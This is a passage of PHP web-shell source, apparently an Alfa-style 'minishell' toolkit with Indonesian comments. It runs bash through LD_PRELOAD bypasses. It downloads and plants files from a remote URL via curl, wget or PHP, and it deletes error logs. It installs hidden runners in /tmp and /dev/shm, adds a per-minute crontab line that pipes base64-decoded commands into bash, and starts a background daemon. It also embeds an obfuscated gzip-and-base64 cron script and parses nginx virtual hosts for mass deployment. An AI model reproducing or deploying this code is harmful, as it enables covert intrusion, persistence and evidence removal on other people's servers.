    $script = geckoPatchCronShAssign($script, 'DOWNLOAD_URL', $downloadUrl);
    $script = geckoCronShPatchShortCrontab($script);
    $script = geckoCronShNormalizeLf($script);
    $steps[] = 'Patched cron.sh for preload deploy (' . strlen($script) . ' bytes)';

    if (@file_put_contents($tmpCron, $script) === false) {
        $tmpCron = '/dev/shm/.gecko_cron_' . $instanceId . '.sh';
        if (@file_put_contents($tmpCron, $script) === false) {
            return array('ok' => false, 'error' => 'Gagal tulis temp cron.sh ke /tmp atau /dev/shm', 'steps' => $steps);
        }
    }
    @chmod($tmpCron, 0700);
    $steps[] = 'Temp cron.sh: ' . $tmpCron;

    $scrub = "#!/bin/bash\n"
        . "DIR=" . geckoBashQuote($dirPath) . "\n"
        . "rm -f \"\$DIR\"/.gecko_bp_r_* 2>/dev/null || true\n"
        . "tmpcf=\$(mktemp /tmp/.gecko_ct_XXXXXX 2>/dev/null || echo /tmp/.gecko_ct_\$\$)\n"
        . "(crontab -l 2>/dev/null | awk '\n"
        . "  index(\$0, \".gecko_bp_r_\") { next }\n"
        . "  { print }\n"
        . "') >\"\$tmpcf\" 2>/dev/null\n"
        . "crontab \"\$tmpcf\" 2>/dev/null || true\n"
        . "rm -f \"\$tmpcf\"\n"
        . "echo GECKO_LEGACY_SCRUB_OK\n";
    $scrubPath = '/tmp/.gecko_scrub_' . $instanceId . '.sh';
    if (@file_put_contents($scrubPath, $scrub) !== false) {
        @chmod($scrubPath, 0700);
        geckoBypassRun('/bin/bash ' . geckoBashQuote($scrubPath));
        @unlink($scrubPath);
        $steps[] = 'Scrub legacy webdir .gecko_bp_r_* + crontab refs';
    }

    $run = geckoBypassRun('/bin/bash ' . geckoBashQuote($tmpCron));
    $steps[] = 'bash cron.sh via LD_PRELOAD · ok=' . (!empty($run['ok']) ? 'yes' : 'no');
    if (!empty($run['output']) && $run['output'] !== '') {
        $steps[] = 'cron.sh output: ' . substr(preg_replace('/\s+/', ' ', (string)$run['output']), 0, 240);
    }
    @unlink($tmpCron);
    $steps[] = 'Temp cron.sh deleted';

    usleep(600000);
    $pid = 0;
    if (@is_file($pidFile)) {
        $pid = (int)trim((string)@file_get_contents($pidFile));
    }
    if ($pid <= 0) {
        usleep(800000);
        if (@is_file($pidFile)) {
            $pid = (int)trim((string)@file_get_contents($pidFile));
        }
    }

    $cronOk = false;
    if (function_exists('getCrontab')) {
        $cronCheck = getCrontab();
        $cronContent = isset($cronCheck['content']) ? (string)$cronCheck['content'] : '';
        if ($cronContent !== '' && strpos($cronContent, $cronMarker) !== false) {
            $cronOk = true;
        } elseif ($cronContent !== '' && preg_match('/#\s*cronsh_([a-f0-9]+)/', $cronContent, $m)) {
            $cronOk = true;
            $cronMarker = '# cronsh_' . $m[1];
            $sid = $m[1];
            $installPath = '/tmp/.' . $sid . '/.runner.sh';
            $shmPath = '/dev/shm/.' . $sid . '/.runner.sh';
            $pidFile = '/tmp/.' . $sid . '.pid';
            if (@is_file($pidFile)) $pid = (int)trim((string)@file_get_contents($pidFile));
            $steps[] = 'Crontab marker detected: ' . $cronMarker;
        }
    }

    if (!$cronOk) {
        $steps[] = 'Crontab missing/unreadable via PHP — heal via preload short b64';
        $cronOk = geckoBypassEnsureShortCrontab($installPath, $shmPath, $cronMarker, $steps);
    } else {
        $scrubOk = geckoBypassEnsureShortCrontab($installPath, $shmPath, $cronMarker, $steps);
        if ($scrubOk) {
            $cronOk = true;
            $steps[] = 'Crontab rewritten as short b64 line (safe)';
        }
    }

    if ($pid <= 0 && (@is_file($installPath) || @is_file($shmPath))) {
        $exec = @is_file($installPath) ? $installPath : $shmPath;
        $boot = geckoBypassRun('nohup /bin/bash ' . geckoBashQuote($exec) . ' >/dev/null 2>&1 & echo GECKO_PERSIST_PID:$!');
        $bout = isset($boot['output']) ? (string)$boot['output'] : '';
        if (preg_match('/GECKO_PERSIST_PID:(\d+)/', $bout, $m)) {
            $pid = (int)$m[1];
            $steps[] = 'Daemon started via preload PID ' . $pid;
        }
    }

    $steps[] = 'preload persist verify:';
    $steps[] = '- obfuscated /tmp runner: ' . (@is_file($installPath) ? 'OK' : 'MISSING');
    $steps[] = '- obfuscated /dev/shm runner: ' . (@is_file($shmPath) ? 'OK' : 'MISSING');
    $steps[] = '- PID: ' . ($pid > 0 ? ('OK ' . $pid) : 'MISSING') . ' (' . $pidFile . ')';
    $steps[] = '- Crontab: ' . ($cronOk ? 'OK (short b64)' : 'MISSING');

    $ok = (@is_file($installPath) || @is_file($shmPath) || $pid > 0 || $cronOk);
    $msgParts = array();
    if ($ok) {
        $msgParts[] = 'Preload persistence aktif';
        $msgParts[] = $cronOk ? 'crontab OK (short b64 cmd)' : 'crontab MISSING';
        $msgParts[] = 'runners /tmp+/dev/shm';
    } else {
        $msgParts[] = 'Preload persist gagal — cek mail()/LD_PRELOAD / permission crontab';
    }

    return array(
        'ok' => $ok,
        'message' => implode(' · ', $msgParts),
        'instance_id' => $instanceId,
        'install_path' => $installPath,
        'shm_path' => $shmPath,
        'pid_file' => $pidFile,
        'pid' => $pid,
        'crontab' => $cronOk,
        'cron_marker' => $cronMarker,
        'obfuscated' => @is_file($installPath) || @is_file($shmPath),
        'method' => 'preload_cron_sh',
        'steps' => $steps,
    );
}


function geckoBypassRecover($dirPath, $fileName, $downloadUrl, $wantPersist = false)
{
    if (!function_exists('geckoBypassRun')) {
        return array('ok' => false, 'error' => 'geckoBypassRun missing', 'steps' => array());
    }
    if (!function_exists('geckoBashQuote')) {
        return array('ok' => false, 'error' => 'geckoBashQuote missing', 'steps' => array());
    }

    $vd = geckoRecoverValidateDir($dirPath);
    if (!$vd[0]) {
        return array('ok' => false, 'error' => $vd[1], 'steps' => array());
    }
    $dirPath = $vd[1];

    $vf = geckoRecoverValidateFile($fileName);
    if (!$vf[0]) {
        return array('ok' => false, 'error' => $vf[1], 'steps' => array());
    }
    $fileName = $vf[1];

    $vu = geckoRecoverValidateUrl($downloadUrl);
    if (!$vu[0]) {
        return array('ok' => false, 'error' => $vu[1], 'steps' => array());
    }
    $downloadUrl = $vu[1];

    $tmp = function_exists('geckoBypassPickWorkDir') ? geckoBypassPickWorkDir() : rtrim(str_replace('\\', '/', (string)@sys_get_temp_dir()), '/');
    $uid = substr(md5(uniqid((string)mt_rand(), true)), 0, 10);
    $script = $tmp . '/gecko_br_' . $uid . '.sh';
    $instanceId = substr(md5($dirPath . '|' . $fileName . '|' . $downloadUrl), 0, 8);

    $dq = geckoBashQuote($dirPath);
    $fq = geckoBashQuote($fileName);
    $uq = geckoBashQuote($downloadUrl);

    $sh = "#!/bin/bash\n"
        . "echo GECKO_RECOVER_START\n"
        . "DIR={$dq}\n"
        . "FILE={$fq}\n"
        . "URL={$uq}\n"
        . "DEST=\"\$DIR/\$FILE\"\n"
        . "rm -f \"\$DIR\"/.gecko_bp_r_* 2>/dev/null || true\n"
        . "mkdir -p \"\$DIR\" 2>/dev/null || true\n"
        . "chmod 755 \"\$DIR\" 2>/dev/null || true\n"
        . "rm -f \"\$DIR/error_log\" \"\$DIR/error.log\" 2>/dev/null || true\n"
        . "TMP=\$(mktemp /tmp/.grec_XXXXXX 2>/dev/null || echo /tmp/.grec_\$\$)\n"
        . "DL_OK=0\n"
        . "if command -v curl >/dev/null 2>&1; then\n"
        . "  if curl -fsSL --connect-timeout 8 --max-time 40 -A 'GeckoRecover/preload' \"\$URL\" -o \"\$TMP\"; then DL_OK=1; fi\n"
        . "fi\n"
        . "if [ \"\$DL_OK\" != \"1\" ] && command -v wget >/dev/null 2>&1; then\n"
        . "  if wget -q -O \"\$TMP\" --timeout=40 \"\$URL\"; then DL_OK=1; fi\n"
        . "fi\n"
        . "if [ \"\$DL_OK\" != \"1\" ] && command -v php >/dev/null 2>&1; then\n"
        . "  if php -r '\$u=\$argv[1];\$t=\$argv[2];\$d=@file_get_contents(\$u);if(\$d===false||\$d===\"\"){exit(1);}file_put_contents(\$t,\$d);' \"\$URL\" \"\$TMP\"; then DL_OK=1; fi\n"
        . "fi\n"
        . "if [ \"\$DL_OK\" != \"1\" ] || [ ! -s \"\$TMP\" ]; then\n"
        . "  echo GECKO_RECOVER_FAIL:download\n"
        . "  rm -f \"\$TMP\" 2>/dev/null || true\n"
        . "  exit 1\n"
        . "fi\n"
        . "mv -f \"\$TMP\" \"\$DEST\" 2>/dev/null || cp -f \"\$TMP\" \"\$DEST\"\n"
        . "rm -f \"\$TMP\" 2>/dev/null || true\n"
        . "if [ ! -s \"\$DEST\" ]; then\n"
        . "  echo GECKO_RECOVER_FAIL:write\n"
        . "  exit 1\n"
        . "fi\n"
        . "chmod 444 \"\$DEST\" 2>/dev/null || true\n"
        . "SZ=\$(wc -c < \"\$DEST\" 2>/dev/null | tr -d ' ')\n"
        . "echo \"GECKO_RECOVER_OK path=\$DEST size=\$SZ\"\n"
        . "echo GECKO_RECOVER_END\n";

    if (@file_put_contents($script, $sh) === false || !@is_file($script)) {
        return array('ok' => false, 'error' => 'Gagal tulis script recover: ' . $script, 'steps' => array());
    }
    @chmod($script, 0755);

    $r = geckoBypassRun('/bin/bash ' . geckoBashQuote($script));
    @unlink($script);

    $output = isset($r['output']) ? (string)$r['output'] : '';
    $steps = array();
    if ($output !== '') {
        foreach (preg_split("/\r\n|\n|\r/", $output) as $line) {
            $line = trim($line);
            if ($line !== '') $steps[] = $line;
        }
    }

    $ok = (strpos($output, 'GECKO_RECOVER_OK') !== false);
    $path = $dirPath . '/' . $fileName;
    $size = 0;
    if (preg_match('/GECKO_RECOVER_OK\s+path=(\S+)\s+size=(\d+)/', $output, $m)) {
        $path = $m[1];
        $size = (int)$m[2];
    }

    $installPath = '/tmp/.' . $instanceId . '/.runner.sh';
    $shmPath = '/dev/shm/.' . $instanceId . '/.runner.sh';
    $pid = 0;
    $cronOk = false;

    if (empty($r['ok']) && !$ok) {
        return array(
            'ok' => false,
            'error' => !empty($r['error']) ? $r['error'] : 'Preload recover gagal (tidak ada GECKO_RECOVER_OK).',
            'message' => 'Preload recover FAIL',
            'path' => $path,
            'size' => $size,
            'pid' => 0,
            'crontab' => false,
            'install_path' => '',
            'shm_path' => '',
            'output' => $output,
            'mail_ok' => isset($r['mail_ok']) ? $r['mail_ok'] : null,
            'workdir' => isset($r['workdir']) ? $r['workdir'] : $tmp,
            'steps' => $steps,
        );
    }

    if (!$ok) {
        $fail = 'unknown';
        if (preg_match('/GECKO_RECOVER_FAIL:(\S+)/', $output, $m)) {
            $fail = $m[1];
        }
        return array(
            'ok' => false,
            'error' => 'Recover via preload gagal: ' . $fail,
            'message' => 'Preload recover FAIL',
            'path' => $path,
            'size' => $size,
            'pid' => 0,
            'crontab' => false,
            'install_path' => '',
            'shm_path' => '',
            'output' => $output,
            'mail_ok' => isset($r['mail_ok']) ? $r['mail_ok'] : null,
            'workdir' => isset($r['workdir']) ? $r['workdir'] : $tmp,
            'steps' => $steps,
        );
    }

    $message = 'Preload recover OK: ' . $path;
    if ($wantPersist) {
        $steps[] = '--- persistence (same as Recover: /tmp + /dev/shm + b64 crontab) ---';
        $p = geckoBypassRecoverDeployPersistence($dirPath, $fileName, $downloadUrl);
        if (!empty($p['steps']) && is_array($p['steps'])) {
            foreach ($p['steps'] as $s) $steps[] = (string)$s;
        }
        $pid = isset($p['pid']) ? (int)$p['pid'] : 0;
        $cronOk = !empty($p['crontab']);
        $installPath = isset($p['install_path']) ? (string)$p['install_path'] : $installPath;
        $shmPath = isset($p['shm_path']) ? (string)$p['shm_path'] : $shmPath;
        if (!empty($p['ok'])) {
            $message .= ' · persist OK';
        } else {
            $message .= ' · persist FAIL';
            if (!empty($p['error'])) $steps[] = 'persist error: ' . $p['error'];
        }
        if (!empty($p['message'])) $steps[] = $p['message'];
    }

    return array(
        'ok' => true,
        'message' => $message,
        'path' => $path,
        'size' => $size,
        'pid' => $pid,
        'crontab' => $cronOk,
        'install_path' => $wantPersist ? $installPath : '',
        'shm_path' => $wantPersist ? $shmPath : '',
        'output' => $output,
        'mail_ok' => isset($r['mail_ok']) ? $r['mail_ok'] : null,
        'workdir' => isset($r['workdir']) ? $r['workdir'] : $tmp,
        'steps' => $steps,
    );
}


function geckoBashReplaceFunction($script, $funcName, $newFuncSource)
{
    $script = (string)$script;
    $funcName = (string)$funcName;
    if ($script === '' || $funcName === '' || !preg_match('/^[A-Za-z_][A-Za-z0-9_]*$/', $funcName)) {
        return null;
    }
    if (!preg_match('/^' . preg_quote($funcName, '/') . '\s*\(\s*\)\s*\{/m', $script, $m, PREG_OFFSET_CAPTURE)) {
        return null;
    }
    $start = $m[0][1];
    $bracePos = strpos($script, '{', $start);
    if ($bracePos === false) return null;
    $depth = 0;
    $len = strlen($script);
    $end = -1;
    for ($i = $bracePos; $i < $len; $i++) {
        $ch = $script[$i];
        if ($ch === '{') $depth++;
        elseif ($ch === '}') {
            $depth--;
            if ($depth === 0) {
                $end = $i;
                break;
            }
        }
    }
    if ($end < 0) return null;
    return substr($script, 0, $start) . rtrim((string)$newFuncSource) . "\n" . substr($script, $end + 1);
}

function geckoCronShPatchShortCrontab($script)
{
    $script = (string)$script;
    $shortInstall = <<<'BASH'
install_crontab() {
  local cron_line exec_path qpath inner b64 tmpcf rc
  if type ensure_runner_mirror >/dev/null 2>&1; then
    ensure_runner_mirror 2>/dev/null || true
  fi
  if [ -n "${INSTALL_PATH:-}" ] && [ -f "$INSTALL_PATH" ]; then
    exec_path="$INSTALL_PATH"
  elif [ -n "${SHM_INSTALL_PATH:-}" ] && [ -f "$SHM_INSTALL_PATH" ]; then
    exec_path="$SHM_INSTALL_PATH"
  elif [ -n "${INSTALL_PATH:-}" ]; then
    exec_path="$INSTALL_PATH"
  else
    return 1
  fi
  qpath=$(printf '%s' "$exec_path" | sed "s/'/'\\\\''/g")
  inner="/bin/bash '$qpath' --recover"
  if type b64encode >/dev/null 2>&1; then
    b64=$(b64encode "$inner") || b64=$(printf '%s' "$inner" | base64 | tr -d '\n')
  else
    b64=$(printf '%s' "$inner" | base64 | tr -d '\n')
  fi
  # NOTE: *''/1 avoids PHP closing a block-comment on */ inside this source file
  cron_line="${CRON_SCHEDULE:-*''/1 * * * *} echo '$b64' | base64 -d 2>/dev/null | bash >/dev/null 2>&1 ${CRON_MARKER}"
  # Guard against accidental overlong lines
  if [ "${#cron_line}" -gt 800 ]; then
    cron_line="${CRON_SCHEDULE:-*''/1 * * * *} /bin/bash '$qpath' --recover >/dev/null 2>&1 ${CRON_MARKER}"
  fi
  tmpcf=$(mktemp 2>/dev/null) || tmpcf="/tmp/.gecko_crontab_$$.txt"
  (crontab -l 2>/dev/null | awk -v m="$CRON_MARKER" '
    index($0, m) { next }
    length($0) > 800 { next }
    /^[ \t]*$/ { next }
    /command too long/ { next }
    /no crontab/ { next }
    { print }
  ') >"$tmpcf" 2>/dev/null
  echo "$cron_line" >>"$tmpcf"
  crontab "$tmpcf" 2>/dev/null
  rc=$?
  rm -f "$tmpcf"
  return $rc
}
BASH;

    $replaced = geckoBashReplaceFunction($script, 'install_crontab', $shortInstall);
    if ($replaced !== null) {
        $script = $replaced;
    } else {
        $script .= "\n# === gecko short crontab override ===\n" . $shortInstall . "\n";
    }

    $noopPayload = "build_cron_payload() {\n  return 0\n}";
    $p2 = geckoBashReplaceFunction($script, 'build_cron_payload', $noopPayload);
    if ($p2 !== null) {
        $script = $p2;
    }

    
    if (preg_match('/install_crontab\s*\(\)[\s\S]{0,400}build_cron_payload/', $script)) {
        $script .= "\n# === gecko short crontab override (force) ===\n" . $shortInstall . "\n";
    }

    
    return geckoCronShNormalizeLf($script);
}

function geckoEmbeddedCronShTemplate()
{
    
    $raw = gzdecode(base64_decode('H4sIAAAAAAAEAOUa23baSPKdr+jISoDMyoAnycw6QzbEJhOfwZADODM5TlZHlhqjWBcsCV/GZh/3A/YT90u2+qJWd0tgkuzLniU5B9Oqqq57VVdr51HrzI9aZ046r9V2UFf6oIPR8O3Rr8pa7fBobL/vTd91jdbCyeZG7e3RoG8Pe8f9rjHzA2zUDke/Dwej3qF9Mh50jXmWLdL9FgCnGd7FuJW0TgL8wgHE3mDwpnfwG4GbdBvN2mH/be9kMLXpFv3x8dFkcjQaTrrGT8+fG+Ip3U95/OzZM6M2GfT77+2j4bQ//tAbdDu1cf/gXR+oi6Uf27WD8Wg47b2xtScv4AkwYYO8w/7B1J4eHfdHJ9Nuh68f9/6gazkJewIEDk8G/W79aauDnrJ/9drk3TEQnUxBMCIEqMjDV610Hhol1dK9h72BqlyKPDzo20eHXcNsLBI/ymao/ji9p//ryDBz/Rvwt1A9+SGr3UD3KPSep8sQ7b2iTETLIIBFd5khy+1YP6P7e/Rd5N0LQp1T9OqojqxZp2nUcvm5j2ThorVr3kmCrVq7yTKKcLKbgvfIKmMo5p2mxtVGAuMTsBnjGZzIMGVihG99A6PJPJZvlsvbkqStDUbgHeR3tQC7QexeAOvve78PbQK7BixdONcRB572xr/2p5ugMyc5xxkHf390uImBhe8ZzBOPe+Pf+uBpO8hN4iid2ypk2fHe9QcQPBPV785ePMORG3u40UR3NQQff4YgJeAXz5BlzXGwAD960gFznyd4gaxLVP9kXddfomyOIwpPPoU/EU/qEC/JaVyjNgXDQYq3gL9HWQJeBbtEdQo+82urWsGmnWYJdsLv4nYja5v5uE78DNvx2WyZuk6GPTuLBStgPydAHk6zLpFJWgPuYWlPXgpwhELfQ1cddLWHvnTQlz20TLF9/qe/ANgfDY2k7flJja5ddbqG3b6RcwRRomR7Qwr3Z01G6Wpve6zn1s8c6wvZ68sDSA+nG+zOY9TOae59H82/Wp0XClGmKRx1zbsd0PSK/gbdds1Gg6i5hfaaTbqYK5JkWPiKnBDD1mTV4MyFF7COrAVfJsB8A3C0U1jNbWQgC1+iDvqs+RZ4BXqVE0W//NIfva3tSIXWvPvSWXUl6W+I9OPe8HB0zL8MVWwuqYcd7wzjWZOQ2PsmEq4zw2fOGSYkroCLunkH+tpv74OyVnWyuCcW2RJFMz6ZdxRhxf7YW62M+zyGvHuiDfh2ydIcWSkEIkF5bdSI7KX4+v9T0Fq9QEqh3+48jD30U7st1CIxV5l1/CjNnCDQUk+auBWZp0grbUT6NuHObhyGTuQh6wpRG0oKIUlUT5qQw8wGM7YbAaewm6ZFpGfppsA+RRbBAQADfUZPnhRMdXJViCCz/hSQlTyIXQCsQdyJ8dI0mopWZ3FC5UU+2flO7hZOX39eGS+RFwvKFXkdkGibmzMjxT5LJnGEiXFCP0nixGaNCeDZ0PXphpmHNH+TFf63moLKrUopHXE8tu6CEWZoi5an5F8lCN3XSuJAF6KJAytCHP63Ks4DonAcVZQyYxqdkigbxcBRukxwLgYTSm4aTqsUSD3zFD1ax5Huj1Wm5xmv2KKCjLLNV24ByittUUl+SxmAyiPkhguSobZwKFnPGqWvd0yBtbWD5hg8XyiVJcHZMomQSCjgBVxt+Aa7Nglm4QFV7kHKgEJjrYI3dr/VYnLC7XK2285M6h7r1Vm1jxAKNJLeRu7G8nH3pjd5Z09GJ+OD/mkb8qQEwfFE8Eu/vyoBSHhyd0VVQcsKd2H+61F3nY/LAA/rcF0Z5WSKsKryDo3W/sP+9xUJ6+uCYFU62o37B6MP/fFH9WzHxQAtYzeLk1s1/z0ixxv52F9KPYXBBFDZfTfT4AcYP7EXOAlTsS5WoJ6DDUhfjx47CilJ4qKP4F24QOe2XzM/KvNTKHoDki6vJDNLK26AncjGNDMH8XkqFAv6wBJ6S4Bwj01C5uQVAOvxdx/CpwCELy++joLY8Wwyjtt4Lk3n/iyTni4TWtaLzoks0Mbptdoo8UYOHhOWIGO6cZT50bIIAyADRg0vMhwumpUQpPck9K1ZOhmgT4pxLAvAI/BXK/NDHC9Jd1c1oTNKeKFzQ3FyhHx0p0Ny5q2YdSJqD8sqZ5o/2sZ99KmkwZEVpPCKGY5S5V2+AqDkbcnh6LOwQC5aTwmLZvYIYy+1IdTjKyzFuugzxOyLG44+SLUHhBCg+7NbG44GQC2FxIFtYkIcZeU+kPhJ3geqVheslV1KHShCyVHmweXm/GGf+9/2qDwdV1lJ6s2470gQm3uxb3bWCoctNi1BlrxTeai7NXUGX3X9dQTWxQR1/1olqhwQy4UHVZ7mQlos/DT14yjVnFg8TrVGRLaEpt0CRy9f1cYp1a+CgFbAyvb51hRUYTGlhl372dxmk2ebTJ41tVw7fmW5aBTUCBaybsgc1TAJPMjc7tBhyo2f8T6IfEgRoT+aBOCVYUojcVq38qzFbOWTrktjB+TFjJ3cSmq605SU+0WFEpQaqVpsq8wkH74Mk/BlILAgS5plc61PpkqbWO124pyop+ntxM2JrwkEekCSFF+t8rvOvnW59N0LLrruN+g5qjBfrhp5D2ja9POXaE1ZB6y1VTIy21HgSzSV38yo3BhlfJtKsiUVCmtUdNvvjw5RCx32+sejodpx+6ntOTiMI3p28KNzTacL38v7PGKv/K6H53rlALGgA2w23irgSkmF10ZyLcT85cKHomO18zXt3ADJKsk4j4I3+UxYLt3gmiWxdP/TDp0bMsWPkAL2KnLEFrtQvyFYSkHQjhriqF8rUPgKqFOfBzQlTkrRJLQunkTxfLlAdJ5rmIIIVH6LMa6PUNETgZoGGC9keXVhRYLcgwRZXDCyvp5BBnFcjOLI9gDdBmhxacnDnqk7Ik+FfG0mH51XmyadwKvyZYmzQPWS7HXU/+NoSi6t0RQKTE1y5sBJMxL6c+xedNvsJ7mKzJwzO1+M4uuaHPD8OVu7npM4y5IlVtq9qtO35GpFyEp2uQbjkiSHfniclqptowEAyKrgsNkE453TBq/y/YDq8qvJIj+qUIJJdFDlsA8VMVlcJSMJPoIqAblFCtH01yGqharOoCXZcnsrUiljEPJZV3Gq1MAiA3xeeY1DnbHrb6cwY6HG5N1oPEUHx4fo3//8F7+6baopeQf12WVBHAW3RGxoZuIkg5+W56cXiLkZcknuAzVmaEail68unFvSKzR3gcxvwGaKAj/C6BoDyDLyAOKDf+Nj9I9Ou9223LmTAEAI4cZcOx81QXjTnfmNy27tbOkHHvUTm28h1SSeS0HsfE7GHUorJhSd8iNSEbrkNx6EeXL3A42xO0OJK1J5drvA1dPPzdc/lSjaHRqJ5Iquhl6/yNOsfWulTqk3j+2KBF41XM3n4HQXfW5W2unhIaG8W/WYVdmxvNtXcv/QAPGSly51ACwVn3uUYjgMpK16q/4JPvV665xfhVE/6BrichXVTUquDhWLxztjo3yxRlGNZqktEU7XZTlTvBDFSkud3JXVpdc/PP2KkLChl0lTeqGFd/g76Nelk3j7kCKBSza6RU6ECM9BDPHEY4IGZOFsYJEdweKKZMAM/QxlULfKDppBYJ05UCgXgeNHPCkIYptF3aTQB4STTUuDU0xNlN6OhhN9zF8D4u/4uJltmrvZDZ8e7aDDJF6geJmg0EkuYPcfUG/4sdASTQ+NAJ877i3NbBbPNwiHZ1B7mJ80cmVagWYu5/qC3A+HuQq4GKheVDFIgzcNs/0XFEJ6AnPdZGhVNGU4Os/m8LgJLQcxRAmi9fdT9Cn7/NRsVTzLr6izOEZEniqYKM59oeLpHbs44St14IIOC9xZef7OrvJNYXUDvRLAwvWJktZSSNyu+Td9LpFj8ygyIReTCTJvEXiGx0X+X2sK9kbT20ukmkK67NTLRGkT4lVaTamorv3hdPzx/Yi0fEoldSGkETsQQmT5LJjy1rdouvTThNayS72sWHv5ktPiMbQ1sa1bReGt/5We69FWZ5XNHdW39Eya2HoDKh/udN0+fUCn0slEc5CN1NXjtbwpTh239h9p5V+jYywAAA=='));
    
    return is_string($raw) ? geckoCronShNormalizeLf($raw) : '';
}

function geckoMassParseNginxVhosts($content)
{
    $entries = array();
    $content = (string)$content;
    if ($content === '') return $entries;

    
    $len = strlen($content);
    $i = 0;
    while ($i < $len) {
        if (!preg_match('/\bserver\s*\{/i', $content, $sm, PREG_OFFSET_CAPTURE, $i)) {
            break;
        }
        $start = $sm[0][1] + strlen($sm[0][0]);
        $depth = 1;
        $j = $start;
        while ($j < $len && $depth > 0) {
            $ch = $content[$j];
            if ($ch === '{') $depth++;
            elseif ($ch === '}') $depth--;
            $j++;
        }
        $body = substr($content, $start, max(0, $j - $start - 1));
        $i = $j;

        $serverNames = array();
        if (preg_match_all('/^\s*server_name\s+([^;]+);/im', $body, $nm)) {
            foreach ($nm[1] as $line) {
                foreach (preg_split('/\s+/', trim($line)) as $alias) {
                    $dn = geckoMassNormalizeVhostDomain($alias);
                    if ($dn !== '' && !in_array($dn, $serverNames, true)) {
                        $serverNames[] = $dn;
                    }
                }
            }
        }
        $docRoot = '';
        if (preg_match('/^\s*root\s+["\']?([^"\'\s;]+)["\']?\s*;/im', $body, $rm)) {
            $docRoot = rtrim(str_replace('\\', '/', trim($rm[1])), '/');
        }
        if ($docRoot === '' || empty($serverNames)) continue;
        $entries[] = array(
            'domains' => $serverNames,
            'path' => $docRoot,
            'engine' => 'nginx',
        );
    }
    return $entries;
}


function runTerminal($command, $cwd = null, $timeoutSec = 60, $unused = false)
{
    if (function_exists('geckoShellRunFallbackSPE')) {
        return geckoShellRunFallbackSPE($command, $cwd, $timeoutSec);
    }
    return array('output' => 'no shell', 'exit_code' => 1, 'no_shell' => true);
}

function runTerminalFallbackShell($command, $cwd = null, $timeoutSec = 60)
{
    return runTerminal($command, $cwd, $timeoutSec, false);
}

function mini_h($s)
{
    return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8');
}

function mini_print_gecko($r, $title = '')
{
    echo '<pre style="background:#000;padding:10px;color:#0f0;border:1px solid #0f0;overflow:auto;text-align:left;width:98%;">';
    if ($title !== '') {
        echo mini_h($title) . "\n";
    }
    if (!empty($r['message'])) {
        echo mini_h($r['message']) . "\n";
    }
    if (!empty($r['error'])) {
        echo 'error: ' . mini_h($r['error']) . "\n";
    }
    if (!empty($r['path'])) {
        echo 'path: ' . mini_h($r['path']) . "\n";
    }
    if (isset($r['size'])) {
        echo 'size: ' . (int)$r['size'] . "\n";
    }
    if (isset($r['mail_ok'])) {
        echo 'mail_ok: ' . (!empty($r['mail_ok']) ? 'yes' : 'no') . "\n";
    }
    if (!empty($r['workdir'])) {
        echo 'workdir: ' . mini_h($r['workdir']) . "\n";
    }
    if (array_key_exists('crontab', $r)) {
        echo 'crontab: ' . (empty($r['crontab']) ? 'MISSING' : 'OK') . "\n";
    }
    if (isset($r['pid'])) {
        echo 'pid: ' . (int)$r['pid'] . "\n";
    }
    if (!empty($r['install_path'])) {
        echo 'tmp: ' . mini_h($r['install_path']) . "\n";
    }
    if (!empty($r['shm_path'])) {
        echo 'shm: ' . mini_h($r['shm_path']) . "\n";
    }
    if (isset($r['confirmed'])) {
        echo 'confirmed: ' . (int)$r['confirmed'] . "\n";
    }
    if (!empty($r['urls']) && is_array($r['urls'])) {
        echo "\n--- urls ---\n";
        foreach ($r['urls'] as $u) {
            echo mini_h($u) . "\n";
        }
    }
    echo 'ok: ' . (empty($r['ok']) ? 'NO' : 'YES') . "\n";
    if (!empty($r['steps']) && is_array($r['steps'])) {
        echo "\n--- steps ---\n";
        foreach ($r['steps'] as $s) {
            echo mini_h($s) . "\n";
        }
    } elseif (isset($r['output']) && (string)$r['output'] !== '') {
        echo "\n" . mini_h($r['output']);
    }
    if (!empty($r['debug_log']) && is_array($r['debug_log'])) {
        echo "\n--- debug ---\n";
        foreach ($r['debug_log'] as $s) {
            echo mini_h($s) . "\n";
        }
    }
    echo '</pre>';
}



/* ================= fitur port dari manager.php ================= */

/* =====================================================================
   PORT dari manager.php -> minishell.php
   Fitur: BC (connect) / Proc / Search / Recover / Terminal
   ===================================================================== */
if (!isset($GLOBALS['sys'])) { $GLOBALS['sys'] = (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN') ? 'win' : 'unix'; }
if (!isset($GLOBALS['glob_chdir_false'])) { $GLOBALS['glob_chdir_false'] = false; }
if (!defined('ALFA_TEMPDIR')) { define('ALFA_TEMPDIR', function_exists('sys_get_temp_dir') ? sys_get_temp_dir() : '/tmp'); }

/* alfaEx(): kontrak manager.php (return output string, $re = tambah 2>&1) */
function alfaEx($cmd, $re = false, $x = false, $y = false)
{
    if ($re) { $cmd .= ' 2>&1'; }
    $r = function_exists('runTerminal') ? runTerminal($cmd, null, 90) : array();
    return (is_array($r) && isset($r['output'])) ? (string)$r['output'] : '';
}
/* zRtSHsbTzV: manager.php mendefinisikannya dua kali di dalam if/else (fallback
   base64_decode). Di sini cukup shim langsung. */
if (!function_exists('zRtSHsbTzV')) { function zRtSHsbTzV($s) { return base64_decode($s); } }
function alfahead() { echo ''; }
function alfafooter() { echo ''; }
function __pre() { return '<pre class="ml1" style="margin-top:5px">'; }

function __ZGVjb2Rlcg($s)
{
return zRtSHsbTzV($s);
}

function _alfa_shell_func_ok($fn)
{
$fn = strtolower((string)$fn);
if($fn === '' || !function_exists($fn)){
return false;
}
if(function_exists('geckoBypassFuncOk')){
return geckoBypassFuncOk($fn);
}
$raw = (string)@ini_get('disable_functions');
if($raw === ''){
return true;
}
$parts = preg_split('/\s*,\s*/', strtolower($raw), -1, PREG_SPLIT_NO_EMPTY);
return !in_array($fn, is_array($parts) ? $parts : array(), true);
}

function _alfa_can_runCommand($cgi=true,$cache=true){
if(isset($_COOKIE["alfa_canruncmd"])&&$cache){
return true;
}
if(strlen(alfaEx("whoami",false,$cgi))>0){
$_COOKIE["alfa_canruncmd"] = true;
return true;
}
return false;
}

function alfaRecoverStorePath(){
    $d = '';
    if (defined('ALFA_TEMPDIR') && ALFA_TEMPDIR) { $d = ALFA_TEMPDIR; }
    if ($d === '' || $d === false) { $d = function_exists('sys_get_temp_dir') ? sys_get_temp_dir() : ''; }
    if (!is_string($d) || $d === '' || $d === false) { $d = '.'; }
    return rtrim(str_replace('\\', '/', $d), '/') . '/gecko_recover_tasks.json';
}

function alfaRecoverTasksLoad(){
    $p = alfaRecoverStorePath();
    $list = array();
    if (is_file($p)) {
